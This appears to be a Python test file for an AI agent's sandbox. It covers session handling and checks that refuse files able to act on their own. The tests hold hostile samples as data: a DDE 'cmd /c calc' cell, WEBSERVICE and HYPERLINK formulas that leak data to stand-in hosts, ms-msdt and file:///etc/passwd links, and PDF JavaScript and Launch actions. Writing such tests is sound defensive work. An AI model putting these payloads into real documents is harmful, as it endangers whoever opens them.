"""Files the agent makes for the person: kept sessions, the pool, delivery, links and limits.

The Azure session pool is tested end to end against a pool that really runs the code; then the
engine with a fake interpreter: delivery, links, limits and figures from tools.
"""

from __future__ import annotations

import asyncio
import io
import json
import os
import shutil
import subprocess  # ruff: ignore[suspicious-subprocess-import] (the fake pool runs Python)
import sys
import time
import zipfile
from collections.abc import Mapping
from dataclasses import dataclass, field
from datetime import timedelta
from pathlib import Path
from types import SimpleNamespace
from typing import Any
from urllib.parse import parse_qs, urlsplit

import httpx
import pytest
import sqlalchemy as sa

from evokai.agents.definitions import FilesDef
from evokai.db import models as m
from evokai.sandbox import files as fl
from evokai.sandbox import interpreter as it
from evokai.sandbox.interpreter import Execution, OutputFile
from evokai.sandbox.tool import (
    SESSION_PURPOSES,
    CodeService,
    SandboxCall,
    _join_lists,
    parse_args,
    parse_files,
    sandbox_session_id,
    shown_by_tools,
    typed_figures,
)
from tests.conftest import Env, Tool
from tests.test_code_run import AWS_KEY

POOL = "https://italynorth.dynamicsessions.io/subscriptions/0000/resourceGroups/rg/sessionPools/p"


def _office(kind: str, *, macro: bool = False) -> bytes:
    part = {"xlsx": "xl/workbook.xml", "docx": "word/document.xml", "pptx": "ppt/presentation.xml"}
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr(part[kind], "<x/>")
        if macro:
            z.writestr("xl/vbaProject.bin", b"\x00")
    return buf.getvalue()


XLSX = _office("xlsx")


def _pdf(text: str = "Vendite di novembre: 1.234,50 euro") -> bytes:
    from reportlab.pdfgen import canvas

    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    c.drawString(72, 720, text)
    c.save()
    return buf.getvalue()


PDF = _pdf()
POLICY = fl.policy_of(FilesDef(enabled=True))


async def _token() -> str:
    await asyncio.sleep(0)
    return "tok-sessions"


class RunningPool:
    """A session pool that runs each execution for real (a Python process in the session's own
    folder), with the files API, as the live pool answered on 13/12/2026."""

    def __init__(self, root: Path) -> None:
        self.root = root
        self.requests: list[httpx.Request] = []

    def _dir(self, request: httpx.Request) -> Path:
        ident = request.url.params["identifier"]
        assert ident and "/" not in ident
        d = self.root / ident
        d.mkdir(exist_ok=True)
        return d

    async def __call__(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        assert request.headers["authorization"] == "Bearer tok-sessions"
        path = request.url.path
        if request.method == "DELETE":
            shutil.rmtree(self.root / request.url.params["identifier"], ignore_errors=True)
            return httpx.Response(204)
        here = self._dir(request)
        if path.endswith("/executions"):
            assert request.url.params["api-version"] == "2025-10-02-preview"
            body = json.loads(request.content)
            assert body["codeInputType"] == "inline" and body["executionType"] == "synchronous"
            code = body["code"].replace("/mnt/data", str(here))
            p = await asyncio.to_thread(
                subprocess.run,
                [sys.executable, "-c", code],
                cwd=here,
                capture_output=True,
                text=True,
                timeout=60,
                check=False,
            )
            return httpx.Response(
                200,
                json={
                    "identifier": request.url.params["identifier"],
                    "status": "Succeeded" if p.returncode == 0 else "Failed",
                    "result": {
                        "stdout": p.stdout,
                        "stderr": p.stderr,
                        "executionResult": "",
                        "executionTimeInMilliseconds": 5,
                    },
                },
            )
        folder = request.url.params.get("path", "")
        if ".." in folder:
            return httpx.Response(400)
        target = here / folder
        if path.endswith("/files") and request.method == "POST":
            target.mkdir(parents=True, exist_ok=True)
            boundary = request.headers["content-type"].split("boundary=")[1].encode()
            part = request.content.split(b"--" + boundary)[1]
            head, _, data = part.partition(b"\r\n\r\n")
            name = head.split(b'filename="')[1].split(b'"')[0].decode()
            (target / name).write_bytes(data[:-2])
            return httpx.Response(200, json={"name": name, "type": "file"})
        if path.endswith("/files"):
            items = (
                [
                    {
                        "name": f.name,
                        "type": "directory" if f.is_dir() else "file",
                        "sizeInBytes": f.stat().st_size,
                    }
                    for f in sorted(target.iterdir())
                ]
                if target.is_dir()
                else []
            )
            return httpx.Response(200, json={"value": items})
        if path.endswith("/content"):
            name = path.split("/files/", 1)[1].rsplit("/content", 1)[0]
            f = target / name
            if f.is_symlink():
                return httpx.Response(400, json={"message": "ERR_SYMLINK_NOT_ALLOWED"})
            if not f.is_file():
                return httpx.Response(404)
            return httpx.Response(200, content=f.read_bytes())
        return httpx.Response(404)

    def client(self) -> httpx.AsyncClient:
        return httpx.AsyncClient(transport=httpx.MockTransport(self))


def _pool(tmp_path: Path) -> tuple[RunningPool, it.ContainerAppsInterpreter]:
    pool = RunningPool(tmp_path)
    return pool, it.ContainerAppsInterpreter(POOL, http=pool.client(), token=_token)


WRITE = """
import os, zipfile
data = open("input/sales.json").read()
print("read", len(data))
with zipfile.ZipFile("output/Vendite novembre.xlsx", "w") as z:
    z.writestr("[Content_Types].xml", "<Types/>")
    z.writestr("xl/workbook.xml", data)
open("output/table.csv", "w").write("a,b\\n1,2\\n")
open("output/page.html", "w").write("<html><script>x</script></html>")
open("output/big.pdf", "wb").write(b"%PDF-1.7" + b"0" * (11 * 1024 * 1024))
open("work.tmp", "w").write("kept")
"""


async def test_a_kept_session_runs_for_real_and_gives_the_allowed_files(tmp_path: Path) -> None:
    pool, sandbox = _pool(tmp_path)
    ident = "evokai-" + "a" * 48
    out = await sandbox.run(
        WRITE, [("sales.json", '{"total": 1234.5}')], timeout=60, session=ident, deliver=POLICY
    )
    assert not out.error, out.stderr
    assert "read 17" in out.stdout
    assert [f.name for f in out.delivered] == ["Vendite novembre.xlsx", "table.csv"]
    book = out.delivered[0].data
    assert book is not None and book.startswith(b"PK")
    assert out.undelivered == ["big.pdf"] and out.skipped == ["page.html"]
    assert [f.name for f in out.files] == ["table.csv"]  # text for the model, as before
    # Kept: no DELETE; the next call finds the working file, and output/ starts empty.
    assert not any(r.method == "DELETE" for r in pool.requests)
    again = await sandbox.run(
        "import os\nprint(sorted(os.listdir('output')), open('work.tmp').read(), "
        "sorted(os.listdir('delivered')))",
        [],
        timeout=60,
        session=ident,
        deliver=POLICY,
    )
    assert "[] kept" in again.stdout and "Vendite novembre.xlsx" in again.stdout
    assert again.delivered == []
    # The input went through the files API, not inside the code.
    uploads = [r for r in pool.requests if r.method == "POST" and r.url.path.endswith("/files")]
    assert uploads and uploads[0].url.params["path"] == "input"
    assert all(
        "1234.5" not in r.content.decode("utf-8", "ignore")
        for r in pool.requests
        if r.url.path.endswith("/executions")
    )
    await sandbox.end(ident)
    assert not (tmp_path / ident).exists()


async def test_a_new_session_is_deleted_and_nothing_is_given_without_a_policy(
    tmp_path: Path,
) -> None:
    pool, sandbox = _pool(tmp_path)
    out = await sandbox.run(WRITE, [("sales.json", "{}")], timeout=60)
    assert not out.error and out.delivered == []
    assert "Vendite novembre.xlsx" in out.skipped
    assert pool.requests[-1].method == "DELETE"
    assert out.session_id.startswith("evokai-") and not (tmp_path / out.session_id).exists()


async def test_failures_and_timeouts_still_delete_a_new_session(tmp_path: Path) -> None:
    pool, sandbox = _pool(tmp_path)
    out = await sandbox.run("1/0", [], timeout=60)
    assert out.error and "ZeroDivisionError" in out.stderr
    assert pool.requests[-1].method == "DELETE"

    class Down(RunningPool):
        async def __call__(self, request: httpx.Request) -> httpx.Response:
            if request.method == "POST" and request.url.path.endswith("/executions"):
                self.requests.append(request)
                return httpx.Response(500, text="secret detail")
            return await super().__call__(request)

    down = Down(tmp_path)
    out = await it.ContainerAppsInterpreter(POOL, http=down.client(), token=_token).run(
        "x", [], timeout=60
    )
    assert out.error and "HTTP 500" in out.stderr and "secret detail" not in out.stderr
    assert down.requests[-1].method == "DELETE"

    pool, sandbox = _pool(tmp_path)
    out = await sandbox.run("import time\ntime.sleep(5)", [], timeout=1)
    assert out.timed_out and out.error and pool.requests[-1].method == "DELETE"


async def test_skill_scripts_run_again_in_a_kept_session(tmp_path: Path) -> None:
    from evokai.agents.skills import Skill, make_file
    from evokai.sandbox.skill_scripts import run_script

    _, sandbox = _pool(tmp_path)
    script = (
        "import json, sys\nargs = json.load(sys.stdin)\n"
        "open('output/r.csv','w').write(open('input/d.json').read())\nprint('ok', args['n'])\n"
    )
    skill = Skill("rep", "Report", "body", (make_file("scripts/run.py", script),))

    async def files_of(name: str) -> list[tuple[str, str]]:
        await asyncio.sleep(0)
        return [("scripts/run.py", script)] if name == "rep" else []

    call = SandboxCall(
        session="evokai-" + "b" * 48, results=[("orders_month", "x,y\n1,2\n")], deliver=POLICY
    )
    args = {
        "name": "rep",
        "script": "scripts/run.py",
        "args": {"n": 1},
        "files": [{"name": "d.json", "fromTool": "orders_month"}],
    }
    for _ in range(2):  # the second run replaces the read-only copy of the first
        out = await run_script(sandbox, args, {"rep": skill}, files_of, None, timeout=60, call=call)
        assert out.ok, out.text
        assert "ok 1" in out.text and [f.name for f in out.files] == ["r.csv"]
        assert out.files[0].data == b"x,y\n1,2\n"


def test_the_bytes_must_be_what_the_name_says() -> None:
    assert fl.checked_kind("a.xlsx", XLSX, POLICY) == "xlsx"
    assert fl.checked_kind("a.docx", XLSX, POLICY) is None  # a workbook named as a document
    assert fl.checked_kind("a.xlsx", _office("xlsx", macro=True), POLICY) is None
    assert fl.checked_kind("a.pdf", PDF, POLICY) == "pdf"
    assert fl.checked_kind("a.xlsx", PDF, POLICY) is None
    assert fl.checked_kind("a.csv", b"a,b\n1,2\n", POLICY) == "csv"
    assert fl.checked_kind("a.csv", b"<html><script>1</script>", POLICY) is None
    assert fl.checked_kind("a.png", PDF, POLICY) is None
    assert fl.checked_kind("a.exe", b"MZ", POLICY) is None
    assert fl.checked_kind(".hidden.pdf", PDF, POLICY) is None
    only = fl.policy_of(FilesDef(enabled=True, types=["pdf"], max_file_mb=1))
    assert fl.checked_kind("a.xlsx", XLSX, only) is None
    assert fl.checked_kind("a.pdf", PDF + b"0" * (2 * 1024 * 1024), only) is None
    assert fl.display_name("a/b\\c\x07.pdf") == "c.pdf"
    d = fl.disposition("Vendite «novembre».xlsx")
    assert d.startswith('attachment; filename="Vendite _novembre_.xlsx"')
    assert "filename*=UTF-8''Vendite%20%C2%ABnovembre%C2%BB.xlsx" in d


def _package(kind: str, parts: Mapping[str, str | bytes]) -> bytes:
    base = {"xlsx": "xl/workbook.xml", "docx": "word/document.xml", "pptx": "ppt/presentation.xml"}
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        parts = dict(parts)
        z.writestr("[Content_Types].xml", parts.pop("[Content_Types].xml", "<Types/>"))
        z.writestr(base[kind], parts.pop(base[kind], "<x/>"))
        for name, data in parts.items():
            z.writestr(name, data)
    return buf.getvalue()


def _rel(type_: str, target: str, external: bool = True) -> str:
    mode = ' TargetMode="External"' if external else ""
    return (
        '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/'
        f'officeDocument/2006/relationships/{type_}" Target="{target}"{mode}/></Relationships>'
    )


W_NS = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'


def _doc(body: str) -> str:
    return f"<w:document {W_NS}><w:body>{body}</w:body></w:document>"


def _pdf_with(change: Any) -> bytes:
    from pypdf import PdfReader, PdfWriter

    writer = PdfWriter(clone_from=PdfReader(io.BytesIO(PDF)))
    change(writer)
    buf = io.BytesIO()
    writer.write(buf)
    return buf.getvalue()


def _link(writer: Any, action: dict[str, Any]) -> None:
    from pypdf.generic import ArrayObject, DictionaryObject, NameObject, NumberObject

    annot = DictionaryObject({
        NameObject("/Type"): NameObject("/Annot"),
        NameObject("/Subtype"): NameObject("/Link"),
        NameObject("/Rect"): ArrayObject([NumberObject(0)] * 4),
        NameObject("/A"): DictionaryObject(action),
    })
    writer.pages[0][NameObject("/Annots")] = ArrayObject([writer._add_object(annot)])


def test_nothing_in_a_file_acts_on_its_own() -> None:
    from pypdf.generic import ArrayObject, DictionaryObject, NameObject, TextStringObject

    def kind(name: str, data: bytes) -> str | None:
        return fl.inspect(name, data, POLICY).kind

    # Office: only the parts a plain document has; links only to web pages and e-mail; fields for
    # page numbers only; no DTD. However attributes are quoted or escaped, the XML reader sees them.
    rels = "word/_rels/document.xml.rels"
    for bad in (
        {"word/_rels/settings.xml.rels": _rel("attachedTemplate", "evil.dotm", external=False)},
        {rels: _rel("image", "https://x.example/p.png")},
        {rels: _rel("image", "https://x.example/p.png").replace('"External"', "'External'")},
        {rels: _rel("image", "https://x.example/p.png").replace('"External"', '"&#69;xternal"')},
        {rels: _rel("hyperlink", "file:///etc/passwd")},
        {rels: _rel("hyperlink", "\\\\host\\share")},
        {rels: _rel("hyperlink", "ms-msdt:/id x")},
        {"word/embeddings/oleObject1.bin": b"\x00"},
        {"word/embeddings/Doc1.docx": b"PK"},
        {"word/activeX/activeX1.xml": "<x/>"},
        {"word/vbaData.xml": "<x/>"},
        {"word/notes.txt": "anything"},
        {
            "[Content_Types].xml": '<Types><Override ContentType="application/'
            'vnd.ms-word.document.macroEnabled.main+xml"/></Types>'
        },
        {
            "word/document.xml": _doc(
                '<w:r><w:instrText> INCLUDEPICTURE "https://x" </w:instrText></w:r>'
            )
        },
        {
            "word/document.xml": _doc(
                "<w:r><w:instrText>INCLUDE</w:instrText></w:r>"
                '<w:r><w:instrText>PICTURE "https://x"</w:instrText></w:r>'
            )
        },
        {"word/document.xml": _doc("<w:fldSimple w:instr='HYPERLINK \"https://x\"'/>")},
        {"word/document.xml": '<!DOCTYPE x [<!ENTITY a "b">]><x>&a;</x>'},
    ):
        assert kind("a.docx", _package("docx", dict(bad))) is None, bad
    page = _doc(
        "<w:p><w:r><w:instrText> PAGE \\* MERGEFORMAT </w:instrText></w:r>"
        "<w:r><w:t>Ricavi IT60X05428</w:t></w:r><w:r><w:t>11101000000123456</w:t></w:r></w:p>"
    )
    checked = fl.inspect(
        "a.docx",
        _package(
            "docx", {"word/document.xml": page, rels: _rel("hyperlink", "https://ok.example/")}
        ),
        POLICY,
    )
    assert checked.kind == "docx" and checked.text.split().count("https://ok.example/") == 1
    assert "IT60X0542811101000000123456" in checked.text  # runs joined: the checks see it whole
    sheet = "xl/worksheets/sheet1.xml"
    assert (
        kind("a.xlsx", _package("xlsx", {sheet: "<c><f>IFERROR(SUM(B2:B9)/C2,0)</f></c>"}))
        == "xlsx"
    )
    for formula in (
        'WEBSERVICE("https://x")',
        'HYPERLINK("https://x/?"&A1)',
        'IMAGE("https://x")',
        "cmd|' /c calc'!A0",
        "[1]Sheet1!A1",
    ):
        assert kind("a.xlsx", _package("xlsx", {sheet: f"<c><f>{formula}</f></c>"})) is None, (
            formula
        )
    for part in (
        "xl/externalLinks/externalLink1.xml",
        "xl/connections.xml",
        "xl/queryTables/q1.xml",
        "customXml/item1.bin",
    ):
        assert kind("a.xlsx", _package("xlsx", {part: "<x/>"})) is None, part
    pres = '<p:sld xmlns:p="p" xmlns:a="a"><a:hlinkClick action="ppaction://program"/></p:sld>'
    assert kind("a.pptx", _package("pptx", {"ppt/slides/slide1.xml": pres})) is None
    # A chart's own workbook inside a presentation is checked as a workbook, within one budget.
    chart_book = _package("xlsx", {sheet: "<c><v>42</v></c>"})
    assert kind("a.pptx", _package("pptx", {"ppt/embeddings/Book1.xlsx": chart_book})) == "pptx"
    macro_book = _package("xlsx", {"xl/vbaProject.bin": b"\x00"})
    assert kind("a.pptx", _package("pptx", {"ppt/embeddings/Book1.xlsx": macro_book})) is None
    filler = "<c>" + "0" * (fl.MAX_PART - 16) + "</c>"
    big = _package("xlsx", {f"xl/worksheets/sheet{i}.xml": filler for i in range(1, 4)})
    books = {f"ppt/embeddings/Book{i}.xlsx": big for i in range(3)}
    assert fl.inspect("a.pptx", _package("pptx", books), POLICY).reason == "too large once unpacked"

    # PDF: what the reader decodes (escaped names, object streams) is walked from the trailer.
    checked = fl.inspect("a.pdf", PDF, POLICY)
    assert checked.kind == "pdf" and "1.234,50" in checked.text
    ok = _pdf_with(
        lambda w: _link(
            w,
            {
                NameObject("/S"): NameObject("/URI"),
                NameObject("/URI"): TextStringObject("https://ok.example/"),
            },
        )
    )
    checked = fl.inspect("a.pdf", ok, POLICY)
    assert checked.kind == "pdf" and checked.text.split().count("https://ok.example/") == 1
    for change in (
        lambda w: _link(
            w,
            {
                NameObject("/S"): NameObject("/JavaScript"),
                NameObject("/JS"): TextStringObject("app.alert(1)"),
            },
        ),
        lambda w: w._root_object.update({
            NameObject("/Names"): DictionaryObject({NameObject("/JavaScript"): DictionaryObject()})
        }),
        lambda w: w.add_attachment("a.txt", b"x"),
        lambda w: w.encrypt(""),
        lambda w: _link(w, {NameObject("/S"): NameObject("/Launch")}),
        lambda w: _link(
            w,
            {
                NameObject("/S"): NameObject("/URI"),
                NameObject("/URI"): TextStringObject("file:///etc/passwd"),
            },
        ),
        lambda w: w._root_object.update({
            NameObject("/OpenAction"): w._add_object(
                DictionaryObject({NameObject("/S"): NameObject("/JavaScript")})
            )
        }),
    ):
        assert kind("a.pdf", _pdf_with(change)) is None

    # CSV: no cell a spreadsheet would run, whatever the separator.
    assert kind("a.csv", b"a;b\n-12,5;-3%\nx;-\n") == "csv"
    for line in (
        "=1+1",
        "+39 06 1234",
        "@SUM(A1)",
        "-2+3+cmd|' /c calc'!A0",
        'a;=HYPERLINK("https://x")',
        "a\t=1",
        "sep=;",
    ):
        assert (
            kind("a.csv", f"a\n{line}\n".encode() if line != "sep=;" else b"sep=;\na;b\n") is None
        ), line
    # Round three: formulas anywhere a workbook keeps them, values a PDF names, every text read.
    wb = "xl/workbook.xml"
    named = '<workbook><definedNames><definedName name="x">WEBSERVICE("https://x")</definedName></definedNames></workbook>'
    assert kind("a.xlsx", _package("xlsx", {wb: named})) is None
    valid = '<worksheet><dataValidation><formula1>IMAGE("https://x")</formula1></dataValidation></worksheet>'
    assert kind("a.xlsx", _package("xlsx", {sheet: valid})) is None
    assert kind("a.xlsx", _package("xlsx", {sheet: "<x/>".encode("utf-16")})) is None
    assert kind("a.xlsx", _package("xlsx", {sheet: "<x>" + "0" * fl.MAX_PART + "</x>"})) is None
    assert kind("a.docx", _package("docx", {"word/media/image1.png": b"MZ not a picture"})) is None
    core = (
        f"<cp:coreProperties xmlns:cp='c'><dc:creator xmlns:dc='d'>{AWS_KEY}</dc:creator>"
        "</cp:coreProperties>"
    )
    checked = fl.inspect("a.docx", _package("docx", {"docProps/core.xml": core}), POLICY)
    assert checked.kind == "docx" and AWS_KEY in checked.inert and AWS_KEY not in checked.text
    attach = _pdf_with(
        lambda w: w.pages[0].update({
            NameObject("/Annots"): ArrayObject([
                w._add_object(
                    DictionaryObject({NameObject("/Subtype"): NameObject("/FileAttachment")})
                )
            ])
        })
    )
    assert kind("a.pdf", attach) is None

    # PNG: text chunks are taken out.
    png = _png_with_text()
    checked = fl.inspect("c.png", png, POLICY)
    assert checked.kind == "png" and checked.data is not None
    assert b"tEXt" in png and b"tEXt" not in checked.data and b"prVt" not in checked.data
    assert checked.data.endswith(png[-12:]) and b"IDAT" in checked.data


def test_pictures_inside_office_files_lose_their_text_chunks() -> None:
    """As a PNG given on its own: only the chunks that draw it, the rest of the package as is."""
    png = _png_with_text()
    deck = _package("pptx", {"ppt/media/image1.png": png, "ppt/slides/slide1.xml": "<p>Ciao</p>"})
    checked = fl.inspect("a.pptx", deck, POLICY)
    assert checked.kind == "pptx" and checked.data is not None
    assert "AKIAIOSFODNN7EXAMPLE" not in checked.inert
    with zipfile.ZipFile(io.BytesIO(deck)) as a, zipfile.ZipFile(io.BytesIO(checked.data)) as b:
        assert a.namelist() == b.namelist()
        image = b.read("ppt/media/image1.png")
        assert b"tEXt" not in image and b"prVt" not in image and b"IDAT" in image
        assert image == fl.inspect("c.png", png, POLICY).data
        for name in a.namelist():
            if name != "ppt/media/image1.png":
                assert a.read(name) == b.read(name)
                assert a.getinfo(name).compress_type == b.getinfo(name).compress_type
    # Given again, it is already clean: the same bytes.
    assert fl.inspect("a.pptx", checked.data, POLICY).data is None
    # Inside a chart's own workbook too.
    book = _package("xlsx", {"xl/media/image1.png": png})
    checked = fl.inspect("a.pptx", _package("pptx", {"ppt/embeddings/Book1.xlsx": book}), POLICY)
    assert checked.kind == "pptx" and checked.data is not None
    with zipfile.ZipFile(io.BytesIO(checked.data)) as b:
        inner = zipfile.ZipFile(io.BytesIO(b.read("ppt/embeddings/Book1.xlsx")))
        assert b"tEXt" not in inner.read("xl/media/image1.png")
    # Without pictures, nothing is repacked.
    assert fl.inspect("a.xlsx", XLSX, POLICY).data is None


def test_a_pdf_stream_unpacks_to_the_checks_bound_for_that_call_only() -> None:
    """A stream past any bound is refused as too large (past pypdf's own, it raised before)."""
    from pypdf import PdfWriter
    from pypdf._configuration import get_configuration
    from pypdf.generic import DecodedStreamObject, NameObject

    w = PdfWriter()
    page = w.add_blank_page(100, 100)
    contents = DecodedStreamObject()
    contents.set_data(b" " * (80 * 1024 * 1024))  # beyond pypdf's 75 MB, packed to ~80 KB
    page[NameObject("/Contents")] = w._add_object(contents.flate_encode())
    buf = io.BytesIO()
    w.write(buf)
    before = get_configuration().zlib_maximum_output_length
    checked = fl.inspect("a.pdf", buf.getvalue(), POLICY)
    assert checked.kind is None and checked.reason == "too large once unpacked"
    assert get_configuration().zlib_maximum_output_length == before  # not process-wide
    # Inside the check, every stream is bound by the check's own 16 MB.
    seen: list[int] = []
    checked_pdf = fl._pdf_checked

    def spy(data: bytes) -> fl.Checked:
        seen.append(get_configuration().zlib_maximum_output_length)
        return checked_pdf(data)

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(fl, "_pdf_checked", spy)
        assert fl.inspect("a.pdf", PDF, POLICY).kind == "pdf"
    assert seen == [fl.MAX_UNPACKED] and before > fl.MAX_UNPACKED


def _png_with_text() -> bytes:
    import struct
    import zlib

    def chunk(kind: bytes, body: bytes) -> bytes:
        return (
            struct.pack(">I", len(body)) + kind + body + struct.pack(">I", zlib.crc32(kind + body))
        )

    head = struct.pack(">IIBBBBB", 1, 1, 8, 0, 0, 0, 0)
    return (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", head)
        + chunk(b"tEXt", b"Comment\x00AKIAIOSFODNN7EXAMPLE")
        + chunk(b"prVt", b"private")
        + chunk(b"IDAT", zlib.compress(b"\x00\x00"))
        + chunk(b"IEND", b"")
    )


async def test_a_read_stops_past_the_cap_even_when_the_listing_said_less() -> None:
    body = b"x" * 5000

    def handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, content=body)

    sandbox = it.ContainerAppsInterpreter(
        "https://italynorth.dynamicsessions.io/subscriptions/s/resourceGroups/r/sessionPools/p",
        http=httpx.AsyncClient(transport=httpx.MockTransport(handler)),
        token=_token,
    )
    assert await sandbox._read("evokai-x", "a.csv", 4999) is None
    assert await sandbox._read("evokai-x", "a.csv", 5000) == body
    with pytest.raises(ValueError, match="https"):
        it.ContainerAppsInterpreter(
            "http://italynorth.dynamicsessions.io/subscriptions/s/resourceGroups/r/sessionPools/p"
        )


def test_typed_figures_and_files_from_tools() -> None:
    figures = {1234567.89, 24.0, 2026.0, 4521.0}
    assert typed_figures("rows = [1234567.89, 24]", figures) == ["1234567.89"]
    # A figure written for a reader, Italian or English, is the figure the tool returned.
    assert typed_figures("t = 'Totale 1.234.567,89 €'", figures) == []
    assert typed_figures('{"notes": "Il margine è 1.234.567,89 €."}', figures) == []
    assert typed_figures('{"notes": "Margin: 1,234,567.89."}', figures) == []
    assert typed_figures("t = 'Punti 4.521'", figures) == []
    # ...but the bare literal is data typed again, next to it or alone.
    assert typed_figures("x = 1234567.89; t = '1.234.567,89 €'", figures) == ["1234567.89"]
    assert typed_figures('{"value": 1234567.89}', figures) == ["1234567.89"]
    # A figure written for a reader that the tools did not return is never a match, and a
    # rounded one is not the tool's figure.
    assert typed_figures("t = 'Totale 7.654.321,00 € o 1.234.568 €'", figures) == []
    # 1.234 is also the literal 1.234, checked as one.
    assert typed_figures("x = 1.234", figures | {1.234}) == ["1.234"]
    assert typed_figures("v = [1,1234.56]", figures | {1234.56}) == ["1234.56"]
    # The pieces inside a figure written for a reader are still literals of their own.
    assert typed_figures("f(1,234.56)", figures | {234.56}) == ["234.56"]
    assert typed_figures("v = [28299,65]", figures | {28299.65, 28299.0}) == ["28299"]
    # An escape before a figure, or underscores in it, do not hide it.
    assert typed_figures(json.dumps({"notes": "Margine:\n1234567.89"}), figures) == ["1234567.89"]
    assert typed_figures("t = 'Totale:\\n1234567.89'", figures) == ["1234567.89"]
    assert typed_figures("x = 1_234_567.89", figures) == ["1_234_567.89"]
    # A number the tools wrote for a reader in their own text, quoted as they wrote it.
    said = [("forecast", json.dumps({"text": "Dicembre previsto a 172.928 €", "v": 98.765}))]
    pieces = figures | {172.928, 98.765}
    assert shown_by_tools(said) == {"172.928"}
    assert typed_figures("n = 'Dicembre previsto a 172.928 €'", pieces, shown_by_tools(said)) == []
    assert typed_figures("n = 'previsto a 172.928 €'", pieces) == ["172.928"]
    # A number of the JSON itself is data: never quoted text.
    assert typed_figures("x = 98.765", pieces, shown_by_tools(said)) == ["98.765"]
    # Nor are the cells of a CSV: they are not text for a reader.
    csv = [("export", "id,amount\n7,1234\n1234,5678\n1.234\n")]
    assert shown_by_tools(csv) == set()
    # Not at the end of the text, as cells of JSON, or before a semicolon either; a number grouped
    # beyond doubt may end a sentence or a cell.
    assert shown_by_tools([("export", "id,amount\n7,1234\n1234,5678")]) == set()
    assert shown_by_tools([("t", json.dumps({"rows": [["7,1234"], ["1.234.567,89"]]}))]) == {
        "1.234.567,89"
    }
    assert shown_by_tools([("t", "7,1234; 8,5678")]) == set()
    assert shown_by_tools([("t", "Margine 28.299,65.\nPunti 1.234 attivi")]) == {
        "28.299,65",
        "1.234",
    }
    cells = figures | {1234.0, 5678.0, 1.234}
    assert typed_figures("rows = [[7,1234], [1234,5678], 1.234]", cells, shown_by_tools(csv)) == [
        "1234",
        "5678",
        "1.234",
    ]
    # Only real escapes are blanked: a backslash before a figure does not hide it.
    assert typed_figures("p = r'\\1234567.89'", figures) == ["1234567.89"]
    assert typed_figures("year = 2026; w = 24; x = 4521.5", figures) == []
    assert typed_figures("id = 'AG4521'", figures) == []
    results = [("orders_month", "first"), ("stock_report", "s"), ("orders_month", "second")]
    _, files = parse_args(
        {
            "code": "x",
            "files": [
                {"name": "a.json", "fromTool": "orders_month"},
                {"name": "b.json", "fromTool": "orders_month", "call": 1},
            ],
        },
        results,
    )
    assert files == [("a.json", "second"), ("b.json", "first")]
    missing = parse_args({"code": "x", "files": [{"name": "a.json", "fromTool": "nope"}]}, results)
    assert isinstance(missing, str) and "call the tool first" in missing
    bad = parse_args(
        {"code": "x", "files": [{"name": "a.json", "fromTool": "orders_month", "call": 9}]}, results
    )
    assert isinstance(bad, str)


def test_a_conversation_has_its_own_session_nobody_can_name() -> None:
    class Keys:
        hash_key = "k1"

    a = sandbox_session_id(Keys(), "app", "u1", "c1")
    assert a == sandbox_session_id(Keys(), "app", "u1", "c1") and len(a) == 55
    others = {
        sandbox_session_id(Keys(), "app", "u2", "c1"),
        sandbox_session_id(Keys(), "app2", "u1", "c1"),
        sandbox_session_id(Keys(), "app", "u1", "c2"),
    }
    assert a not in others and len(others) == 3
    Keys.hash_key = "k2"
    assert sandbox_session_id(Keys(), "app", "u1", "c1") != a


# The engine: a fake interpreter that keeps sessions and gives files.


@dataclass
class FakeKept:
    kind: str = "azure-sessions"
    region: str = "italynorth"
    identifier: str = "p"
    keeps_sessions: bool = True
    delivers_files: bool = True
    processor: str = "azure-container-apps-sessions"
    usage_model: str = "azure:container-apps-sessions"
    delivered: list[OutputFile] = field(
        default_factory=lambda: [
            OutputFile("Vendite.xlsx", "application/octet-stream", data=XLSX),
            OutputFile("fake.pdf", "application/pdf", data=XLSX),
        ]
    )
    calls: list[dict[str, Any]] = field(default_factory=list)
    ended: list[str] = field(default_factory=list)
    started: set[str] = field(default_factory=set)

    async def run(self, code: str, files: list[Any], *, timeout: float, **kw: Any) -> Execution:
        assert timeout > 0
        self.calls.append({"code": code, "files": files, **kw})
        session = kw.get("session")
        new = session is None or session not in self.started
        if session:
            self.started.add(session)
        return Execution(
            stdout="done\n",
            exit_code=0,
            session_ms=2_000,
            session_id=session or "x",
            delivered=list(self.delivered) if kw.get("deliver") else [],
            new_session=new,
        )

    async def end(self, session: str) -> bool:
        self.ended.append(session)
        return True


def _adm(env: Env) -> dict[str, str]:
    return {"Authorization": f"Bearer {env.admin_key}"}


async def _enable(env: Env, fake: Any, **code: Any) -> None:
    env.svc.code = env.svc.engine.code = CodeService(env.svc.settings, fake)
    r = await env.client.patch(
        "/agent/v1/admin/grants",
        json={"changes": [{"kind": "code", "name": "*", "value": True}]},
        headers=_adm(env),
    )
    assert r.status_code == 200, r.text
    cur = (await env.client.get("/agent/v1/admin/agents", headers=_adm(env))).json()["items"]
    helper = next(a for a in cur if a["name"] == "helper")
    helper.pop("version")
    helper["code"] = {"enabled": True, **code}
    r = await env.client.put("/agent/v1/admin/agents/helper", json=helper, headers=_adm(env))
    assert r.status_code == 200, r.text


FILES = {"files": {"enabled": True}}


async def test_files_reach_the_person_with_a_link_only_they_get(env: Env) -> None:
    fake = FakeKept()
    await _enable(env, fake, **FILES)
    env.script.add("function:primary", [Tool("code_run", {"code": "make()"})], ["Ecco il file."])
    tok = await env.token()
    events = await env.chat(tok["token"], text="fammi un excel")
    conv = tok["conversationId"]
    # The conversation's own session, kept; the policy given.
    call = fake.calls[0]
    assert call["session"] == sandbox_session_id(env.svc.keyring, env.app_id, "u1", conv)
    assert call["deliver"].max_files == 5
    shown = [e["file"] for e in events if e["type"] == "file"]
    assert [f["name"] for f in shown] == ["Vendite.xlsx"]  # fake.pdf is a workbook: refused
    f = shown[0]
    assert f["mediaType"] == fl.MEDIA_TYPES["xlsx"] and f["size"] == len(XLSX)
